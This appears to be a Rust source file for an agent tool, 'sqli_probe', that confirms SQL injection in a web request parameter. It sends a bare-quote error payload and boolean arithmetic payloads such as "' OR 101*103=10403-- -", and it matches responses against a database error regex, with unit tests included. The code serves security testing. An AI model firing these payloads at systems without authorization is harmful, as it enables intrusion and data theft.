//! Confirm SQL injection at a
//! request parameter. Fires a bare-quote error payload and a nonce arithmetic
//! boolean pair (`z..z' OR a*b=ab-- -` vs `=ab+1`): the pair is confirmed only
//! when the answers follow the condition each time it is asked, i.e. the
//! server evaluated the arithmetic (an echo or a new id proves nothing).

use std::sync::{LazyLock, PoisonError};
use std::time::Duration;

use regex::Regex;
use rever_tools_api::tool::{BoxFuture, Tool, ToolContext, ToolDef};
use rever_tools_api::utils::{ToolResult, err, ok};
use rever_tools_http::{build_request_spec, restore_marker, send};
use serde_json::{Value, json};

use crate::answers::Rounds;
use crate::args::{text, validate};
use crate::common::{
    apply_payload, form_slot_to_marker, has_marker, is_form_urlencoded, pick_prime, query_has,
    random_nonce, url_slot_to_marker,
};
use crate::{pretty, schema};

const SEND_TIMEOUT: Duration = Duration::from_secs(15);

/// DB/driver error signatures that leak into a response body (`/..../i`).
static SQL_ERROR_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(sql synta|syntax error|unclosed quotation|mysql|mariadb|postgres|\bpsql\b|sqlite|programmingerror|operationalerror|integrityerror|jdbc|odbc)",
    )
    .expect("valid")
});

/// A condition payload: the same text but for the compared number, so that the server has
/// to work it out to tell the true one from the false one.
fn condition(a: u32, b: u32, nonce: &str, pair: usize, truth: bool) -> String {
    let miss = if truth { 0 } else { 1 + pair as u32 };
    format!("{nonce}' OR {a}*{b}={}-- -", a * b + miss)
}

/// Snap a byte index to the nearest valid UTF-8 char boundary (up or down).
fn snap_boundary(s: &str, index: usize, up: bool) -> usize {
    let mut i = index.min(s.len());
    if up {
        while i < s.len() && !s.is_char_boundary(i) {
            i += 1;
        }
    } else {
        while i > 0 && !s.is_char_boundary(i) {
            i -= 1;
        }
    }
    i
}

/// `m ? body.slice(m.index-30, m.index+60) : body.slice(0, 120)`, UTF-8 safe.
fn preview(body: &str) -> String {
    match SQL_ERROR_RE.find(body) {
        Some(m) => {
            let lo = snap_boundary(body, m.start().saturating_sub(30), true);
            let hi = snap_boundary(body, m.start() + 60, false);
            body.get(lo..hi).unwrap_or("").to_owned()
        }
        None => body.chars().take(120).collect(),
    }
}

pub struct SqliProbe;

impl Tool for SqliProbe {
    fn def(&self) -> ToolDef {
        ToolDef::new(
            "sqli_probe",
            "Confirm SQL injection at a request parameter. Fires a bare-quote payload (error-based: DB error signature in the response) and a nonce arithmetic boolean pair (`z..z' OR 2*3=6-- -` vs `=7`). When the two answers differ the pair is asked twice more with new numbers: it is confirmed only when the difference follows the condition every time, i.e. the server evaluated the arithmetic. An echo, a new id or a time proves nothing. At most 7 requests. Pass param=<query or form field name> and the tool marks the slot itself. Login/search form fields are the classic carriers. A positive result is data-exfiltration class; record as critical.",
            schema(
                json!({
                    "requestId": { "type": "string" },
                    "param": { "type": "string", "description": "Query or form field that carries the value (e.g. \"username\") — the tool marks it with § itself" },
                    "a": { "type": "integer", "description": "First factor (test determinism; default random prime)" },
                    "b": { "type": "integer", "description": "Second factor (default random prime)" }
                }),
                &["requestId"],
            ),
        )
    }

    fn call<'a>(&'a self, ctx: &'a ToolContext, args: Value) -> BoxFuture<'a, ToolResult> {
        Box::pin(async move {
            if let Err(refusal) = validate(&self.def(), &args) {
                return refusal;
            }
            let request_id = text(&args, "requestId").unwrap_or_default().to_owned();
            let param = text(&args, "param").map(str::to_owned);
            let a = args
                .get("a")
                .and_then(Value::as_u64)
                .map(|n| n as u32)
                .unwrap_or_else(pick_prime);
            let b = args
                .get("b")
                .and_then(Value::as_u64)
                .map(|n| n as u32)
                .unwrap_or_else(pick_prime);
            let nonce = random_nonce();

            let mut base = {
                let store = ctx.traffic.lock().unwrap_or_else(PoisonError::into_inner);
                match build_request_spec(&store, Some(&request_id), None) {
                    Ok(spec) => restore_marker(spec),
                    Err(error) => return err(error),
                }
            };

            if let Some(param) = &param {
                if query_has(&base.url, param) {
                    base.url = url_slot_to_marker(&base.url, param);
                } else {
                    base.body = Some(form_slot_to_marker(
                        base.body.as_deref().unwrap_or(""),
                        param,
                    ));
                }
            }
            if !has_marker(&base) {
                return err(
                    "no injectable slot: pass param=<query or form field name> (e.g. param: \"username\") or stage a request with a literal § marker first",
                );
            }

            let form_body = is_form_urlencoded(&base);
            let mut results: Vec<Value> = Vec::new();
            let mut contexts: Vec<&str> = Vec::new();
            let out = send(
                &apply_payload(&base, &format!("{nonce}'"), form_body),
                SEND_TIMEOUT,
            )
            .await;
            results.push(json!({
                "context": "error",
                "status": out.status,
                "preview": preview(&out.body),
            }));
            if SQL_ERROR_RE.is_match(&out.body) {
                contexts.push("error");
            }

            let mut rounds = Rounds::default();
            let mut texts = vec![(a, b, nonce)];
            while let Some((pair, truth)) = rounds.next() {
                // New for each pair, so that no answer can be a copy of an earlier one.
                if texts.len() == pair {
                    texts.push((pick_prime(), pick_prime(), random_nonce()));
                }
                let (a, b, nonce) = &texts[pair];
                let payload = condition(*a, *b, nonce, pair, truth);
                let out = send(&apply_payload(&base, &payload, form_body), SEND_TIMEOUT).await;
                results.push(json!({
                    "context": if truth { "bool-true" } else { "bool-false" },
                    "status": out.status,
                    "preview": preview(&out.body),
                }));
                rounds.answered(truth, &[&payload], &out);
            }
            let difference = rounds.verdict();
            if difference.is_some() {
                contexts.push("boolean");
            }

            let sqli = !contexts.is_empty();
            let note = if sqli {
                "SQL injection confirmed (error signature and/or an answer that followed the condition three times) — data exfiltration class, record as critical."
            } else {
                "No DB error signature and no answer that follows the condition; the value likely does not reach a query unsafely."
            };
            ok(pretty(&json!({
                "sqli": sqli,
                "contexts": contexts,
                // The place of the answer that followed the condition.
                "difference": difference,
                "note": note,
                "results": results,
            })))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_condition_differs_from_its_twin_only_in_the_compared_number() {
        assert_eq!(
            condition(101, 103, "zXYZz", 0, true),
            "zXYZz' OR 101*103=10403-- -"
        );
        assert_eq!(
            condition(101, 103, "zXYZz", 0, false),
            "zXYZz' OR 101*103=10404-- -"
        );
        // An even and an odd miss, so that the answers cannot follow that either.
        assert_eq!(
            condition(101, 103, "zXYZz", 1, false),
            "zXYZz' OR 101*103=10405-- -"
        );
    }

    #[test]
    fn matches_only_db_driver_error_signatures() {
        assert!(SQL_ERROR_RE.is_match(
            r#"{"error":{"type":"ProgrammingError","message":"You have an error in your SQL syntax"}}"#
        ));
        assert!(SQL_ERROR_RE.is_match("mysql.connector.errors.ProgrammingError"));
        assert!(SQL_ERROR_RE.is_match(r#"(sqlite3.OperationalError) near "z": syntax error"#));
        assert!(!SQL_ERROR_RE.is_match("Invalid user or password"));
        assert!(!SQL_ERROR_RE.is_match("Welcome to the secure terminal"));
    }
}
